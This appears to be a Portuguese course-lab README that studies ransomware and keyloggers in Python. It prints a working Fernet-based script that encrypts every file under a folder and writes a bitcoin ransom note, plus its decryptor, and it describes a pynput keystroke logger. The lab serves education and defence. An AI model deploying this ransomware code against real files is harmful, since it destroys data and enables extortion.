# Laboratório de Ransomware e Keylogger com Python

## Sobre o projeto

Este repositório reúne as atividades práticas desenvolvidas durante o desafio da [DIO](https://www.dio.me/), com foco no estudo de Ransomware e Keylogger utilizando Python.

O objetivo é compreender, em ambiente controlado e educacional, como essas ameaças funcionam, quais recursos utilizam e quais riscos representam para a segurança da informação.

Os testes são realizados com arquivos fictícios e sem importância, exclusivamente para fins de aprendizado.

## Objetivos

- Compreender o funcionamento de um Ransomware.
- Conhecer o processo de criptografia e descriptografia de arquivos.
- Entender o funcionamento de um Keylogger.
- Conhecer bibliotecas Python utilizadas nesses experimentos.
- Identificar riscos relacionados à captura de informações.
- Estudar medidas de prevenção e defesa.

## Ambiente utilizado

- **Sistema operacional:** Windows 11
- **Linguagem:** Python
- **Editor de código:** Visual Studio Code
- **Bibliotecas:** Cryptography e Pynput

---

# 1. Ransomware

## Aula 1 — Construindo nosso ambiente

Foi criada uma pasta principal chamada `Malware`.

Dentro dela, foi criada a pasta `test_files`, contendo dois arquivos fictícios utilizados nos testes:

- `senhas.txt`: arquivo com algumas senhas de exemplo.
- `dados_confidenciais.txt`: arquivo com informações fictícias, representando dados de uma possível vítima.

Estrutura inicial:

```text
Malware/
└── test_files/
    ├── senhas.txt
    └── dados_confidenciais.txt
```

## Aula 2 — Criando as funções do Ransomware

Foi criado o arquivo `ransomware.py`, responsável por simular o processo de criptografia dos arquivos de teste.

O código utiliza a biblioteca `cryptography`, por meio do módulo `Fernet`, para realizar a criptografia.

### Código utilizado

```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados! \n")
        f.write("Envie 1 bitcoin para o endereço X e envia o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")

    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)

    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

### Entendendo o código

- `gerar_chave()`: cria uma chave de criptografia e salva no arquivo `chave.key`.
- `carregar_chave()`: carrega a chave armazenada.
- `criptografar_arquivo()`: realiza a criptografia do conteúdo de um arquivo.
- `encontrar_arquivos()`: percorre o diretório `test_files` e identifica os arquivos que serão utilizados no teste.
- `criar_mensagem_resgate()`: cria um arquivo de texto com uma mensagem fictícia de resgate.
- `main()`: coordena a execução das funções.

## Aula 3 — Executando o script e criptografando os arquivos

Após a criação do script, foi realizada a execução para testar a criptografia dos arquivos.

Comando utilizado:

```powershell
python .\ransomware.py
```

Durante a execução, o programa:

1. Gera uma chave de criptografia.
2. Salva a chave no arquivo `chave.key`.
3. Localiza os arquivos dentro de `test_files`.
4. Criptografa os arquivos encontrados.
5. Cria o arquivo `LEIA ISSO.txt` com a mensagem fictícia de resgate.

### Resultado observado

Após a execução:

- O arquivo `chave.key` foi criado.
- Os arquivos `senhas.txt` e `dados_confidenciais.txt` ficaram criptografados.
- O arquivo `LEIA ISSO.txt` foi criado.

Estrutura após a execução:

```text
Malware/
├── test_files/
│   ├── senhas.txt
│   └── dados_confidenciais.txt
├── ransomware.py
├── chave.key
└── LEIA ISSO.txt
```

## Aula 4 — Descriptografando os arquivos

Nesta etapa, foi criado o arquivo `descriptografar.py`, responsável por recuperar os arquivos utilizando a chave gerada anteriormente.

### Código utilizado

```python
from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)

    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")

    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)

    print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```

### Entendendo o código

- `carregar_chave()`: carrega a chave de criptografia armazenada em `chave.key`.
- `descriptografar_arquivo()`: utiliza a chave para recuperar o conteúdo original dos arquivos.
- `encontrar_arquivos()`: percorre o diretório `test_files` para localizar os arquivos.
- `main()`: executa o processo de recuperação dos arquivos.

### Executando a descriptografia

Comando utilizado:

```powershell
python .\descriptografar.py
```

A descriptografia utiliza a mesma chave que foi gerada durante a criptografia.

### Resultado esperado

```text
Arquivos restaurados com sucesso
```

Com a chave correta, os arquivos criptografados podem ser restaurados ao conteúdo original.

### Cuidados importantes

- A chave `chave.key` deve ser preservada.
- É necessário utilizar a mesma chave empregada na criptografia.
- A perda da chave pode impedir a recuperação dos arquivos.
- Os testes devem ser realizados somente com arquivos fictícios ou cópias.

### Conclusão da etapa

A etapa de Ransomware permitiu compreender, na prática, o funcionamento básico da criptografia de arquivos, a geração e o armazenamento de uma chave e o processo de recuperação dos dados.

---

# 2. Keylogger

## Aula 1 — Conhecendo o Keylogger

Nesta aula, foi iniciada a etapa de estudo sobre Keylogger.

Um Keylogger é um tipo de programa capaz de registrar as teclas pressionadas em um teclado. Dependendo de sua implementação, pode ser utilizado para monitoramento autorizado ou de maneira maliciosa para capturar informações privadas.

Foi criada uma pasta chamada `keylogger` para organizar os arquivos desta etapa.

## Aula 2 — Preparando o ambiente e instalando a biblioteca

O desenvolvimento será realizado utilizando o Visual Studio Code (VS Code).

Para trabalhar com captura de eventos do teclado, foi apresentada a biblioteca Python `pynput`.

### Instalação

Com o terminal aberto no VS Code, foi utilizado o comando:

```bash
pip install pynput
```

A biblioteca `pynput` permite trabalhar com eventos de teclado e mouse por meio do Python.

## Aula 3 — Criando nosso Keylogger

Dentro da pasta `keylogger`, foi criado o arquivo:

```text
keylogger.py
```

Na aula, foi apresentado um código utilizando `pynput.keyboard` para acompanhar eventos de teclado e registrar as teclas em um arquivo chamado `log.txt`.

### Funcionamento apresentado

O código da aula utiliza os seguintes recursos:

- `from pynput import keyboard`: importa o módulo de teclado da biblioteca.
- `IGNORAR`: define teclas modificadoras que não serão registradas individualmente.
- `on_press(key)`: função chamada quando uma tecla é pressionada.
- `key.char`: permite identificar teclas comuns, como letras, números e símbolos.
- `keyboard.Key.space`: identifica a barra de espaço.
- `keyboard.Key.enter`: identifica a tecla Enter.
- `keyboard.Key.tab`: identifica a tecla Tab.
- `keyboard.Key.backspace`: identifica a tecla Backspace.
- `keyboard.Key.esc`: identifica a tecla Esc.
- `log.txt`: arquivo utilizado no exemplo para armazenar os registros.
- `keyboard.Listener`: mecanismo apresentado para acompanhar eventos do teclado.

### Observação sobre segurança

O exemplo apresentado na aula utiliza um listener que pode acompanhar eventos do teclado fora de uma janela específica. Esse comportamento pode registrar informações sensíveis, como senhas, mensagens e dados pessoais.

Por esse motivo, a implementação deve ser estudada apenas em ambiente próprio e autorizado. Para demonstrações práticas neste repositório, a alternativa segura é limitar a captura a uma janela própria, informar claramente quando o registro estiver ativo e não transmitir os dados para terceiros.

### Objetivo da etapa

Compreender como um Keylogger funciona, conhecer a biblioteca `pynput` e identificar os riscos de programas capazes de registrar entradas do teclado.

---

# 3. Medidas de prevenção e defesa

Algumas medidas importantes para reduzir os riscos relacionados a Ransomware e Keylogger:

- Manter o sistema operacional e os programas atualizados.
- Utilizar antivírus e ferramentas de proteção confiáveis.
- Evitar executar arquivos de origem desconhecida.
- Não abrir links e anexos suspeitos.
- Utilizar senhas fortes e autenticação multifator.
- Realizar backups periódicos dos arquivos importantes.
- Manter cópias de segurança desconectadas do computador.
- Monitorar programas desconhecidos e comportamentos suspeitos.
- Evitar instalar bibliotecas e programas de fontes não confiáveis.

# 4. Conclusão

O projeto apresenta atividades práticas para compreender o funcionamento de duas ameaças conhecidas no campo da segurança da informação: Ransomware e Keylogger.

Na primeira etapa, foi possível estudar a criptografia e a recuperação de arquivos utilizando Python e a biblioteca Cryptography.

Na segunda etapa, foi iniciada a exploração dos conceitos de Keylogger e da biblioteca Pynput, observando como eventos de teclado podem ser identificados e quais riscos estão associados ao registro de informações digitadas.

O projeto tem finalidade exclusivamente educacional e busca ampliar o conhecimento sobre segurança da informação, funcionamento de ameaças digitais e medidas de prevenção.

